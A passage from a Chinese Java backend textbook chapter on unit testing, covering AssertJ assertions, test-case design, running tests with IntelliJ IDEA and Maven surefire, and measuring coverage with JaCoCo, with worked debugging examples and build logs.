Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5

### hasSize 和 contains 通过了， containsExactly 要求元素和顺序都完全一致。运行结果：

Expecting actual: \["机械键盘", "鼠标垫", "数据线"\]

to contain exactly (and in same order): \["机械键盘", "数据线", "鼠标垫"\]

but there were differences at these indexes: - element at index 1: expected "数据线" but was "鼠标垫"

 - element at index 2: expected "鼠标垫" but was "数据线"

### extracting 先从每个元素中取出一个属性，再对属性列表断言。两个订单中有一个已经支付，断言“全部是 待支付”：

**Java**

assertThat(orders).extracting(Order::getStatus).containsOnly(OrderStatus.PENDING\_PAYMENT);

Expecting ArrayList: \[PAID, PENDING\_PAYMENT\]

to contain only: \[PENDING\_PAYMENT\]

but the following element(s) were unexpected: \[PAID\]

| 类型断言 assertThat(obj).isInstanceOf(String.class) |  |  失败时会说明实际类型： | to be an instance of: |
| --- | --- | --- | --- |
| java.lang.String but was instance of: java.math.BigDecimal |  | 。 |  |
| **48.10.3 异常断言** | **48.10.3 异常断言** | **48.10.3 异常断言** | **48.10.3 异常断言** |
| **CouponCalculatorTest.java（节选）** |  |  | **Java** |

assertThatThrownBy(() -\> calculator.discountOf(coupon, amount)) .isInstanceOf(BusinessException.class)

 .hasMessage("订单金额 " + amount + " 未达到使用门槛 300.00") .extracting("errorCode").isEqualTo(ErrorCode.COUPON\_NOT\_APPLICABLE);

一条链完成了类型、消息和错误码三项检查。 extracting("errorCode") 按属性名读取异常对象的 getErrorCode() 。常用的消息断言还有 hasMessageContaining 、 hasMessageStartingWith ；另一种等价写法 是 assertThatExceptionOfType(BusinessException.class).isThrownBy(() -\> ...) 。三种失败的运行结果 （节选）：

Expecting throwable message: "订单 A3 不能从【待支付】变为【已发货】"

to contain: "不能从【待支付】变为【已取消】"

but did not.

Expecting code to raise a throwable.

\[Extracted: errorCode\] expected: COUPON\_NOT\_AVAILABLE

 but was: ORDER\_STATUS\_INVALID

### 第一段是消息不符，AssertJ 还会附上那个异常的完整堆栈；第二段是代码根本没有抛出异常；第三段是错误 码不符， \[Extracted: errorCode\] 说明比较的是提取出来的属性。

Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5

### 48.10.4 软断言：AssertJ 版的 assertAll

**Java**

`SoftAssertions.assertSoftly(softly -> {` `     softly.assertThat(pay("299.99" `, `null)).as(`"门槛下边界"`).isEqualTo("270.00");`

`     softly.assertThat(pay("300.00" `, `null)).as(`"恰好满`  300").isEqualTo("270.00"); ` `     softly.assertThat(pay("500.00" `, `null)).as(`"恰好满`  500").isEqualTo("470.00"); `

```
});
```

`pay(`小计, 折扣率) 是演示类中的辅助方法，用一件商品的购物车调用 `PriceCalculator` 。三个期望值中故意 写错了两个，运行结果（节选）：

`Multiple Failures (2 failures)-- failure 1 --` \[门槛下边界\] 

```
expected: 270.00 but was: 299.99
```

`-- failure 2 --` \[恰好满`  500]  `

```
expected: 470.00 but was: 440.00
```

`as(...)` 给断言起名字，出现在方括号里。软断言会执行完全部断言再统一报告，作用与 JUnit 的 `assertAll` 相同。

**开发者思维** **用 JUnit 的断言还是 AssertJ？** 两者都能完成工作，关键是**同一个项目、同一个测试类中保持一致**。比较实际的分工是：简单的相等、 真假判断用哪个都行；集合、异常属性、复杂对象优先用 AssertJ，它的失败信息能省下大量排查时间。 本章前半部分用 JUnit 自带的断言，是为了先讲清 JUnit 本身；48.15 节以后的计算类测试改用 AssertJ。

你还会在 Spring 的测试代码中遇到第三种风格 **Hamcrest**： `assertThat(x, is(equalTo(y)))` 。网上很 多 MockMvc 示例写成 `jsonPath("$.status", is(404))` ，其中的 `is(...)` 就是 Hamcrest 匹配器；第 49 章使用的是不依赖 Hamcrest 的等价写法 `jsonPath("$.status").value(404)` 。读懂即可，新代码不 必主动选择它。

**常见错误** **AssertJ 只写了 assertThat，忘了写断言方法** **错误写法**： `assertThat(calculator.calculate(items, null));`

**后果**： `assertThat` 只是创建了一个“断言对象”，没有调用 `isEqualTo` 等方法，就什么也没有检查。 代码能编译，测试永远通过。

**正确写法**：每个 `assertThat(...)` 后面至少接一个断言方法。AssertJ 给 `assertThat` 标注了 `@CheckReturnValue` ，IDEA 会对这种“返回值被忽略”的调用给出警告。SpotBugs 也认识这个注解， 但它默认不分析测试代码：作者开启 `includeTests` 后，这处问题只是一条 Low 级别的 `RV_RETURN_VALUE_IGNORED` ，第 53 章那种只检查主代码、阈值为 Medium 的门禁拦不住它，所以不能 指望工具替你兜底。

Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5

### 48.11 测试什么：设计测试用例 MUST KNOW

测试写得再规范，用例选错了也没用。下面四种方法帮助你系统地找出“应该测哪些输入”。

### 48.11.1 等价类划分

**等价类划分（Equivalence Partitioning）**：把所有可能的输入分成若干组，同一组中的输入会被程序以相 同的方式处理，每组只需要选几个代表。以迷你项目中“满 300 减 30”的优惠券为例，订单金额可以分成三 类：

无效类 null、0、负数

抛出 IllegalArgumentException

有效类：未达门槛

0.01 到 299.99 订单金额

抛出 COUPON\_NOT\_APPLICABLE

有效类：达到门槛 300.00 及以上

优惠 30.00

“100 元”和“200 元”属于同一类，测了一个，再测另一个几乎得不到新的信息；而“-1 元”和“100 元”属于不同的类，必须分别测试。48.1.1 节那位同事的问题就在这里：他手工试的 100、200、500 元，全 都落在“不打折”或“远离门槛”的类中。

### 48.11.2 边界值分析

**边界值分析（Boundary Value Analysis）**：错误最喜欢出现在等价类的边界上， \> 和 `>=` 只差一个字符。 对每个边界，测试“边界本身”和“紧挨着它的两侧”。本章代码中的边界：

| **规则** | **边界用例** |
| --- | --- |
| 满 300 减 30 | 299.99、300.00、300.01 |
| 折后金额越过门槛 | 333.33 打九折为 299.997，舍入后恰好 300.00 |
| 四舍五入到分 | 0.05 打九折为 0.045， `HALF_UP` 得 0.05 |
| 有效期 \[开始, 结束) | 开始时刻本身可用、结束前 1 秒可用、结束时刻本身不可用 |
| 30 分钟支付超时 | 29 分 59 秒未超时，恰好 30 分钟已超时 |

Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5

| **规则** | **边界用例** |
| --- | --- |
| 实付至少 0.01 元 | 20 元的无门槛券用于 20.00 元的订单，优惠 19.99 |
| 数据类型的极限 | 金额超过 `int` 范围（48.14 节的 30 亿元） |

| 半开区间  |  | `[start, end)` 是第 13 章的约定：包含起点，不包含终点。它的边界最容易写错，所以三个时刻都 |  |
| --- | --- | --- | --- |
| 要测。 |  |  |  |
| **通俗理解** |  |  | **等价类像分组体检，边界值像卡着年龄线的人** |

学校体检时把学生按年级分组，同一组用同一套检查项目，每组抽查几个人就能发现这组的普遍问题， 这就是等价类。而最容易出错的，往往是那些“恰好 18 岁”“恰好满 1.2 米”的人：规则写的是“满 18 岁”，还是“超过 18 岁”？边界值分析专门检查这些卡在线上的人。

### 48.11.3 异常路径

正常路径只有一条，出错的方式却有很多。为每个方法问一遍：

- 参数为 **null**、**空**（空字符串、空集合）时怎样？
- 数值为 **0**、**负数**、**超出上限**时怎样？
- 对象处于**不允许该操作的状态**时怎样（已支付的订单再取消）？
- 依赖的外部系统**失败或超时**时怎样（第 49 章用 Mockito 模拟）？

每个异常路径都要断言三件事：**异常类型**、**消息或错误码**、**没有留下副作用**。

### 48.11.4 状态转换

有状态的对象（订单、支付单、优惠券）要按**状态转换**来设计用例：每一条合法的流转都要测，更重要的是每 一条**不合法**的流转也要测，因为线上事故大多来自“不该发生的状态变化”。48.9.4 节的 36 种组合正是这种 思路：合法 5 条、非法 31 条、终态不能离开。另外还要考虑重复操作，例如重复的支付回调应当幂等（第 39、57 章）。

### 48.11.5 BigDecimal 的断言方式

金额一律用 `BigDecimal` （第 6 章），断言时有一个老陷阱： `BigDecimal.equals` 同时比较**数值和精度** **（scale）**， `270` 与 `270.00` 不相等。几种写法的对比：

| **写法** | **比较什么** | **评价** |
| --- | --- | --- |
| `assertEquals(new BigDecimal("270.00"),actual)` | 数值 + 精度 | 契约要求“两位小数”时使用，期望值必须写全精度 |
| `assertEquals(0, expected.compareTo(actual))` | 只比较数值 | 能用，但失败时只显示 `expected: <0> but was:<1>` |
| `assertThat(actual).isEqualByComparingTo("270"`) | 只比较数值 | 推荐，失败信息清楚 |
| `assertThat(actual).isEqualTo("270.00")` | 数值 + 精度 | 推荐，可再接 `.hasScaleOf(2)` 强调精度 |

Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5

怎么选？看业务契约。 `PriceCalculator` 承诺返回两位小数，JSON 中会输出 `270.00` ，数据库字段是 `DECIMAL(12,2)` ，所以它的测试比较数值和精度；如果只关心数值（例如中间计算结果），就用 `isEqualByComparingTo` 。

**调试训练** **金额明明是 270，断言却失败** **现象（Symptom）**：手工计算 300 元满减后应付 270，测试中写 `assertEquals(new` `BigDecimal("270"), payable)` ，却失败了；换成 AssertJ 的 `isEqualTo` 也一样。另一位同事用 `double` 验证一个简单的加法，同样失败。

**错误信息（Error Message）**：

```
org.opentest4j.AssertionFailedError: expected: <270> but was: <270.00>expected: 270
 but was: 270.00
org.opentest4j.AssertionFailedError: expected: <0.3> but was: <0.30000000000000004>
```

**可能原因（Possible Causes）**：1. `BigDecimal` 的精度不同；2. 计算结果真的错了，只是看起来接 近；3. 用 `double` 表示金额。

**排查过程（Investigation）**：1. 仔细比较两边的字符串： `270` 与 `270.00` 数值相同，只差小数位数， 问题出在比较方式上。2. 查看 `BigDecimal.equals` 的说明：只有数值和 scale 都相同才相等。3. `0.1 +`

`0.2` 的结果是 `0.30000000000000004` ，这是二进制浮点数无法精确表示 0.1 的必然结果（第 4、6 章）。 **根本原因（Root Cause）**： `new BigDecimal("270")` 的 scale 是 0，计算结果 `270.00` 的 scale 是 2， `equals` 认为它们不相等； `double` 的加法存在表示误差。

**修复（Fix）**：

**Java**

`assertEquals(new` `BigDecimal`(` "270.00"), payable);         `` //  `_契约要求两位小数_ ` assertThat(payable).isEqualByComparingTo("270");         `` //  `_只关心数值_

`assertEquals(0.3`, `0.1` + `0.2`, ` 1e-9);                      `` // double  `_必须给出误差范围_

**预防（Prevention）**：金额一律用 `BigDecimal` ，并用字符串构造；先想清楚“精度是不是契约的一部 分”，再选择断言方式。作者还验证了 `isEqualByComparingTo` 的失败信息：比较 `270.00` 与 `"300"` 时，显示为 `expected: 300 but was: 270.00` ，数值上的差异一目了然。

### 48.12 运行测试：IDEA 与 Maven MUST KNOW

### 48.12.1 在 IDEA 中运行与调试测试

IntelliJ IDEA 内置了 JUnit 5 支持：

- **运行**：测试类和测试方法左侧有绿色三角形图标，点击即可运行；光标放在方法内按 `Ctrl+Shift+F10` ， 运行光标所在的测试。也可以在项目视图中右键 `src/test/java` 或某个包，选择 `Run 'Tests in ...'` 。
- **查看结果**：Run 窗口左侧是测试树，按 `@DisplayName` 、 `@Nested` 和参数化显示名分层展示；点击失败的 测试，右侧显示失败信息和堆栈，比较字符串时还可以点击 `Click to see difference` 并排查看差异。
- **调试**：在测试或被测代码中设置断点（ `Ctrl+F8` ），点击绿色图标选择 `Debug` ，就能逐行观察变量。排查 “结果为什么是 300.00”时，这比加打印语句高效得多。

Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5

- **只重跑失败的测试**：Run 窗口工具栏的 Rerun Failed Tests 按钮。
- **覆盖率**：选择 Run ... with Coverage ，编辑器左侧会用颜色标出哪些行被执行过（48.13 节）。

### 要知道：对于 Maven 项目，IDEA 默认使用自己的 JUnit 启动器运行测试，不经过 surefire（除非在 Maven

### 的 Runner 设置中开启了“把构建和运行委托给 Maven”），所以它不受 surefire 命名规则的限制。一个名 为 PriceCalculatorChecks 的测试类在 IDEA 中能正常运行， mvn test 却会跳过它。提交之前一定要用 mvn test 跑一遍，CI 使用的是 Maven，而不是你的 IDE。

## 48.12.2 mvn test 与 surefire 报告

### 在项目根目录执行 mvn test ，Maven 会依次编译主代码、编译测试代码，再由 surefire 运行测试（第 18 章）。配套工程的运行结果（节选，路径已改写，长行已折行）：

\[INFO\] --- surefire:3.5.6:test (default-test) @ ch48-junit5 --- \[INFO\] Using auto detected provider org.apache.maven.surefire.junitplatform.JUnitPlatformProvider \[INFO\] T E S T S

\[INFO\] Running OrderNoGenerator 订单号 \[INFO\] Tests run: 6, Failures: 0, Errors: 0, Skipped: 0, Time elapsed: 0.237 s

 -- in OrderNoGenerator 订单号 \[INFO\] Running CouponCalculator 优惠券计算

\[INFO\] Running 非法输入 \[INFO\] Tests run: 6, Failures: 0, Errors: 0, Skipped: 0, Time elapsed: 0.414 s -- in 非法输入 ...

\[INFO\] Running OrderStatus 状态流转 \[INFO\] Tests run: 53, Failures: 0, Errors: 0, Skipped: 0, Time elapsed: 0.129 s

 -- in OrderStatus 状态流转 ...

\[INFO\] Results: \[INFO\] Tests run: 174, Failures: 0, Errors: 0, Skipped: 1

\[INFO\] --- jacoco:0.8.16:report (report) @ ch48-junit5 --- \[INFO\] Analyzed bundle 'ch48-junit5' with 16 classes

\[INFO\] BUILD SUCCESS

几个统计字段的含义：**Tests run** 是执行的测试数，参数化测试的每组数据、 @RepeatedTest 的每一次重复都 单独计数，所以 OrderStatusTest 有 53 个；**Failures** 是断言失败；**Errors** 是测试中抛出了意外的异常； **Skipped** 是被跳过的测试（ @Disabled ，或者 Assumptions.assumeTrue(...) 这类“假设”不成立时主动跳 过）。只要 Failures 或 Errors 不为 0，构建就会失败，后面的打包、安装都不会执行。 surefire 还会在 target/surefire-reports 中为每个测试类生成两份报告：

### com.example.minimall.entity.ProductTest.txt 是纯文本摘要， TEST- com.example.minimall.entity.ProductTest.xml 是 XML 报告，包含每个测试的名称、耗时和失败堆栈。CI 系统读取的是 XML 报告（第 53 章）。

## 48.12.3 只运行一部分测试

### 调试一个失败的测试时，没必要每次都跑全部 174 个。surefire 的 test 参数可以指定类、方法和通配符， 作者逐一实测的结果如下：

| **命令** | **运行的测试** | **实测数量** |
| --- | --- | ---: |
| mvn test -Dtest=PriceCalculatorTest | 一个类，包括它的 @Nested 内部类 | 20 |
| mvn test -Dtest=OrderStatusTest#should\_matchStateDiagram | 一个方法 | 36 |

Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5

| **命令** | **运行的测试** | **实测数量** |
| --- | --- | ---: |
| mvn test -Dtest='PriceCalculatorTest$Rules' | 一个 @Nested 内部类 | 12 |
| mvn test -Dtest='Coupon\*Test' | 通配符匹配的类 | 37 |
| mvn test -Dtest=ProductTest,OrderTest | 多个类，逗号分隔 | 10 |
| mvn test -Dgroups=slow | 带 @Tag("slow") 的测试 | 1 |

- 方法名也可以用通配符，或用 + 连接多个方法。例如 -Dtest='ProductTest#should\_throw\*' 实测运行了 2 个测试。注意方法过滤只作用于外层类自己的方法： -Dtest='OrderTest#should\_\*' 只运行了外层的 1 个测试， @Nested 内部类中的方法不会被匹配。
- $ 在 Shell 中会被当作变量的开头， \* 也可能被展开，所以这类参数一律用单引号括起来（Git Bash 与 PowerShell 都适用）。
- 指定的测试一个都没有匹配上时，surefire 会让构建失败，并提示 No tests matching pattern "NoSuchTest" were executed! (Set -Dsurefire.failIfNoSpecifiedTests=false to ignore this error.) 。在多模块项目中，只有部分模块包含这个测试时，就需要加上这个参数。

**调试训练** **测试明明写了，却从来没有运行** **现象（Symptom）**：同事从网上的旧教程抄了一个 CouponRuleTest ，为了确认它在工作，故意把期望 值写成 999.99 。项目里有一个旧依赖顺带引入了 JUnit 4 的 jar（ junit:junit ，例如 Testcontainers 1.x 就依赖它），所以这个类能编译。 mvn test 却是 BUILD SUCCESS 。另一个类

PriceCalculatorChecks 中的测试直接调用了 fail(...) ，也没有任何反应。 **错误信息（Error Message）**：没有任何错误，这正是它危险的地方。作者在配套工程的副本中加入 junit:junit:4.13.2 测试依赖（模拟被旧依赖带进来的 JUnit 4）和三个有问题的类， mvn test 的结果 从 174 变成了 175： CouponRuleTest 和 PriceCalculatorChecks 连 Running ... 这一行都没有出现； BrokenSignatureTest 中写了 4 个 @Test 方法，只运行了 1 个：

\[INFO\] Running com.example.minimall.service.BrokenSignatureTest \[INFO\] Tests run: 1, Failures: 0, Errors: 0, Skipped: 0, Time elapsed: 0.001 s

 -- in com.example.minimall.service.BrokenSignatureTest

用 mvn test -Dtest=CouponRuleTest 单独运行那个抄来的测试，同样“成功”：

\[INFO\] Tests run: 0, Failures: 0, Errors: 0, Skipped: 0 \[INFO\] BUILD SUCCESS

**可能原因（Possible Causes）**：1. 导入了 JUnit 4 的 org.junit.Test ，而项目中没有 Vintage 引擎；

2. 类名不符合 surefire 的命名规则；3. 测试方法是 private 或 static ，或者有返回值；4. 构建命令带 了 -DskipTests ；5. 测试类是抽象类或放错了目录（例如放进了 src/main/java ）。 **排查过程（Investigation）**：1. **先看数量**：新增了测试， Tests run 却没有相应增加，就说明有测试 没跑。2. 在输出中搜索类名，看有没有 Running 类名 这一行。3. 打开测试类，检查 import： CouponRuleTest 第一行就是 import org.junit.Test; 。4. 检查类名： PriceCalculatorChecks 不匹配 Test\* 、 \*Test 、 \*Tests 、 \*TestCase 中的任何一个；用 -Dtest=PriceCalculatorChecks 显式指定后 它会运行，并如期失败，这就确认了是命名问题。5. 检查方法签名： BrokenSignatureTest 中的 private void privateTest() 、 static void staticTest() 、 int returnsValue() 都被 JUnit 5.12 静 默忽略了。作者把 JUnit 换成 6.0.3 再运行，发现阶段会打印警告（节选，长行已折行）：

Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5

```
WARNING: TestEngine with ID 'junit-jupiter' encountered 3 non-critical issues during test discovery:
(1) [WARNING] @Test method
    'static void com.example.minimall.service.BrokenSignatureTest.staticTest()'
    must not be static. It will not be executed.
(2) [WARNING] @Test method
    'int com.example.minimall.service.BrokenSignatureTest.returnsValue()'
    must not return a value. It will not be executed.
(3) [WARNING] @Test method
    'private void com.example.minimall.service.BrokenSignatureTest.privateTest()'
    must not be private. It will not be executed.
```

### 根本原因（Root Cause）：surefire 只把名字匹配规则的类交给 JUnit Platform；Jupiter 引擎只认领

### `org.junit.jupiter.api.Test` 标注的、非 private、非 static、返回 void 的方法。JUnit 4 的 `@Test` 只 有 Vintage 引擎认识，项目中没有它，这些测试就没有任何引擎认领。三种情况都不是错误，所以构建 是绿的。

### 修复（Fix）：

**Java**

` import org.junit.jupiter.api.Test;       `` //  `_不是_`  org.junit.Test `

`class` `PriceCalculatorChecksTest` { ` //  `_类名以_`  Test  `_结尾_ `@Test`

 `void` ` should_xxx() { }                 `` //  `_包级访问、非_`  static `_、返回_`  void ` }

### 如果是一个有大量 JUnit 4 老测试的项目，暂时无法全部迁移，可以添加测试依赖 `org.junit.vintage:junit-vintage-engine` （版本由 JUnit BOM 管理），让老测试先跑起来，再逐步迁 移。

**预防（Prevention）**：新写的测试**先让它失败一次**，亲眼看到红色，再改成正确的期望值，这样能确认 它真的被执行了（48.14 节 TDD 天然做到了这一点）；关注每次构建的 `Tests run` 数量；把带进 JUnit 4 的依赖排除掉，错误的 import 就会直接编译失败（练习 48-3、48-14），或用 Checkstyle 等工具禁 止导入 `org.junit.Test` ；团队约定测试类一律以 `Test` 结尾；升级到会报告发现问题的 JUnit 版本 （5.13 及以上，包括 JUnit 6）。

### 48.13 测试覆盖率：JaCoCo SHOULD KNOW

## 48.13.1 覆盖率是什么

**测试覆盖率（Code Coverage）** 衡量的是：运行测试时，被测代码中有多大比例**被执行过**。Java 项目最常 用的工具是 **JaCoCo**（Java Code Coverage）。它以 Java 代理（ `-javaagent` ）的方式挂在测试 JVM 上， 在类加载时往字节码里插入“探针”，记录哪些指令执行过，测试结束后写入 `target/jacoco.exec` ； `report` 目标再结合 class 文件和源码，生成 HTML、XML、CSV 报告。

| **计数器** | **含义** | **说明** |
| --- | --- | --- |
| 指令（Instructions） | 执行过的字节码指令比例 | 粒度最细，不受代码排版影响 |
| 分支（Branches） | `if` 、 `switch` 、 `&&` 等每个出口是否都走过 | 最能反映“条件有没有测全” |

Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5

| **计数器** | **含义** | **说明** |
| --- | --- | --- |
| 行（Lines） | 至少执行过一条指令的源码行 | 最直观，但会掩盖分支遗漏 |
| 方法、类（Methods、Classes） | 至少被调用过一次的方法和类 | 粒度最粗 |
| 圈复杂度（Complexity） | 按独立路径数统计的覆盖情况 | 用来估计“还差几个用例” |

## 48.13.2 配置 JaCoCo

**pom.xml（节选）** **XML**

\<plugin\> \<groupId\>org.jacoco\</groupId\>

 \<artifactId\>jacoco-maven-plugin\</artifactId\> \<version\>0.8.16\</version\>

 \<executions\> _\<!-- 1. 测试 JVM 启动前挂上 JaCoCo 代理，记录哪些代码被执行过 --\>_ \<execution\>

 \<id\>prepare-agent\</id\> \<goals\>\<goal\>prepare-agent\</goal\>\</goals\> \</execution\>

 _\<!-- 2. 测试结束后生成报告：target/site/jacoco/index.html --\>_ \<execution\>

 \<id\>report\</id\> \<phase\>test\</phase\>

 \<goals\>\<goal\>report\</goal\>\</goals\> \</execution\>

 _\<!-- 3. 质量门禁：优惠券模块的行覆盖率和分支覆盖率都不能低于 90% --\>_ \<execution\>

 \<id\>check\</id\> \<goals\>\<goal\>check\</goal\>\</goals\>

 \<configuration\> \<rules\>

 \<rule\> \<element\>PACKAGE\</element\>

 \<includes\>\<include\>com.example.minimall.coupon\</include\>\</includes\> \<limits\>

 \<limit\> \<counter\>LINE\</counter\>

 \<value\>COVEREDRATIO\</value\> \<minimum\>0.90\</minimum\>

 \</limit\> \<limit\>

 \<counter\>BRANCH\</counter\> \<value\>COVEREDRATIO\</value\> \<minimum\>0.90\</minimum\>

 \</limit\> \</limits\>

 \</rule\> \</rules\>

 \</configuration\> \</execution\>

 \</executions\> \</plugin\>

### prepare-agent 并不运行测试，它只是设置一个名为 argLine 的 Maven 属性。surefire 启动测试 JVM 时会读取这个属性，代理就挂上去了。日志中可以看到这一步（路径已改写，长行已折行）：

Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5 \[INFO\] --- jacoco:0.8.16:prepare-agent (prepare-agent) @ ch48-junit5 --- \[INFO\] argLine set to -javaagent:C:\\\\Users\\\\you\\\\.m2\\\\repository\\\\org\\\\jacoco\\\\org.jacoco.agent \\\\0.8.16\\\\org.jacoco.agent-0.8.16-runtime.jar

 =destfile=C:\\\\dev\\\\ch48-junit5\\\\target\\\\jacoco.exec

- **report** 默认绑定在 verify 阶段，这里改到 test 阶段，执行 mvn test 就能拿到报告。
- **check** 默认绑定在 verify 阶段，规则写在 \<rules\> 中：对 com.example.minimall.coupon 这个包，行 （ LINE ）和分支（ BRANCH ）的覆盖比例（ COVEREDRATIO ）都不得低于 0.90。执行 mvn verify ，末尾的 运行结果是：

\[INFO\] --- jacoco:0.8.16:check (check) @ ch48-junit5 --- \[INFO\] Analyzed bundle 'ch48-junit5' with 16 classes

\[INFO\] All coverage checks have been met. \[INFO\] BUILD SUCCESS

**重要说明** **项目路径中不要有中文** 作者把配套工程复制到一个名为“中文路径”的目录下运行，测试 JVM 一启动就退出了。日志中先是 JaCoCo 代理的 java.io.FileNotFoundException: ...\\????\\target\\jacoco.exec (The filename, directory name, or volume label syntax is incorrect) ，最后是 surefire 的 The forked VM terminated without properly saying goodbye. VM crash or System.exit called? 。原因是 - javaagent 参数经过命令行传给子 JVM 时，按 Windows 的系统代码页（“非 Unicode 程序的语 言”）编码。作者的电脑是英文系统，代码页为 1252，中文无法表示，变成了问号。中文 Windows 一 般能正常表示中文路径，但不同工具对非 ASCII 路径的支持参差不齐，最稳妥的做法是：**工程路径和** **Windows 用户名都只用英文字母和数字**。

### 48.13.3 读懂覆盖率报告

用浏览器打开 target/site/jacoco/index.html ，首页按包列出覆盖率。配套工程的真实数据（由报告首页整 理）：

| **包** | **指令覆盖率** | **分支覆盖率** | **未覆盖行 / 总行数** |
| --- | ---: | ---: | --- |
| 合计 | 96% | 96%（119 个分支中缺 4 个） | 10 / 214 |
| coupon | 100% | 97% | 0 / 57 |
| service | 100% | 100% | 0 / 43 |
| legacy | 100% | 100% | 0 / 18 |
| entity | 92% | 91% | 6 / 63 |
| exception | 84% | 无分支 | 4 / 18 |
| common 、 validation | 100% | 100% 或无分支 | 0 / 15 |

点进某个类可以看到源码，每一行都有颜色：**绿色**表示完全覆盖，**黄色**表示只走过部分分支（把鼠标停在行首 的菱形标记上，会提示类似 1 of 3 branches missed. ），**红色**表示从未执行。逐个看这几处不是绿色的代 码，比看百分比有价值得多：

Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5

- **Coupon 的 switch (type)** ：提示 1 of 3 branches missed. 。两个枚举常量都处理了，缺的是 switch 语句隐含的“其他值”出口，测试永远走不到，可以接受。
- **Product 构造器中的两个校验**（名称为空、库存为负）：两个 if 行是黄色（只走过“校验通过”的分 支），两个 throw 行是红色。这是**真实的遗漏**，构造器的校验规则一条都没有测试（练习 48-11）。
- **Product.changePrice 也是红色的**： ProductTest 只测了“改价为负数被拒绝”，从没测过“改价成 功”。 this.price = requirePrice(newPrice); 这一行其实调用过 requirePrice ，但 JaCoCo 的探针插 在一段指令的末尾，只有执行到后面的探针，才认定前面的指令执行过；异常在 requirePrice 中抛出， 这一行没能走到探针，所以整行都不算覆盖。JaCoCo 官方 FAQ 也提到：抛出异常的代码行会显示为未覆 盖。
- **Order 的两个 getter、** **ErrorCode 的两个 getter、** **BusinessException 的单参数构造器**：这些代码在本 章工程中根本没有被使用。不值得为它们专门写测试；如果真的没人用，更好的做法是删掉。

这就是覆盖率报告的正确用法：**用它找出没有被测试的重要逻辑，再判断要不要补测试**，而不是追着百分比 跑。

### 48.13.4 覆盖率门禁

为了演示门禁的效果，作者删掉了 CouponCalculatorTest 中“折扣券”那一组嵌套测试，再执行 mvn verify 。运行结果：

\[INFO\] Tests run: 167, Failures: 0, Errors: 0, Skipped: 1 ...

\[INFO\] --- jacoco:0.8.16:check (check) @ ch48-junit5 --- \[WARNING\] Rule violated for package com.example.minimall.coupon: branches covered ratio is 0.84, but expected minimum is 0.90

\[INFO\] BUILD FAILURE

所有测试都通过了，构建却因为覆盖率不达标而失败。行覆盖率仍然有 93%，是分支覆盖率先跌破了门槛： 折扣券的计算逻辑和“有没有最高优惠”的分支都没人测了。第 53 章会把这个检查放进 CI，任何人提交了 “只加代码、不加测试”的改动，合并请求都会被拦下。

门禁的阈值要合理：对核心业务模块（价格、优惠、订单状态）要求高一些，对胶水代码、配置类可以不设门 禁；老项目可以从当前水平起步，只要求“不降低”，再逐步提高。

### 48.13.5 为什么不要盲目追求 100%

覆盖率只能说明“哪些代码**没有**被测试”，不能说明“被执行的代码**被正确地验证了**”。作者写了一个反面教 材：

**PriceCalculatorCoverageOnlyTest.java（反面教材）** **Java** @Test

void touchEveryBranch() { for (String subtotal : new String\[\]{"100.00", "300.00", "500.00"}) {

 calculator.calculate(List.of(new CartItem(new BigDecimal(subtotal), 1)), null); calculator.calculate(List.of(new CartItem(new BigDecimal(subtotal), 1)),

 new BigDecimal("0.90")); }

 tryCall(() -\> calculator.calculate(null, null)); _// tryCall 吞掉所有异常_ tryCall(() -\> calculator.calculate(List.of(), null));

Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5 ` //  `_数量为_`  0 `_、折扣率为_`  0  `_和_`  1.5  `_的调用同样包在_`  tryCall  `_中，此处省略_

```
}
```

它一个断言都没有。只运行它，JaCoCo 显示 `PriceCalculator` 的 26 行、18 个分支**全部覆盖**。接着作者把 代码中“满 500 减 60”的 60 改成 50，模拟一个真实的 bug，这个测试**仍然通过**，覆盖率仍然是 100%； 而 48.16 节真正的 `PriceCalculatorTest` 立刻失败：

```
[ERROR]   PriceCalculatorTest.should_applyDiscountThenFullReduction(BigDecimal, BigDecimal,          BigDecimal)[5]
expected: 440.00 but was: 450.00
```

此外，最后 10% 的覆盖率往往最贵：枚举 `switch` 隐含的默认分支、防御性的“不可能发生”检查、简单的 getter，为它们写测试花的时间多，发现 bug 的机会少。80% 左右的有效覆盖率，加上对核心逻辑的认真断 言，通常比 100% 的“执行过”更有价值。

想衡量“测试能不能发现 bug”，可以了解**变异测试（Mutation Testing）** **ADVANCED** ：工具（Java 中常 用 PIT）自动对代码做成百上千个小修改，例如把 `>=` 改成 \> 、把 60 改成 0，再运行测试，看有多少“变异 体”能被测试杀死。上面那个没有断言的测试只能杀死让代码直接抛出异常的变异体：作者手工把 `if (rate` `== null)` 改成 `if (rate != null)` ，它因为空指针异常而报错；把满减门槛的 `>= 0` 改成 `> 0` ，它照样通 过。凡是只改变计算结果的变异，它一个也发现不了。

**警告** **不要把覆盖率当作考核指标** 一旦覆盖率成为考核员工的 KPI，最省事的“达标”方法就是写上面那种没有断言的测试：数字很好 看，保护作用为零，还让人产生虚假的安全感。覆盖率门禁的作用是**防止明显的退步**，不是衡量测试质 量；测试质量要靠代码评审去看断言写得是否充分、边界选得是否合理。

**调试训练** **配置了 surefire 之后，覆盖率报告消失了** **现象（Symptom）**：为了给测试 JVM 限制内存，同事在 pom.xml 中给 surefire 加了 `<argLine>-` `Xmx256m</argLine>` 。之后 `mvn verify` 照样成功，但 `target/site/jacoco` 目录不见了，覆盖率门禁也 不再报错，哪怕删掉一半测试。

**错误信息（Error Message）**：没有错误，只有两行 INFO（路径已改写）：

```
[INFO] --- jacoco:0.8.16:report (report) @ ch48-junit5 ---
[INFO] Skipping JaCoCo execution due to missing execution data file.
[INFO] --- jacoco:0.8.16:check (check) @ ch48-junit5 ---
[INFO] Skipping JaCoCo execution due to missing execution data file:
       C:\dev\ch48-junit5\target\jacoco.exec[INFO] BUILD SUCCESS
```

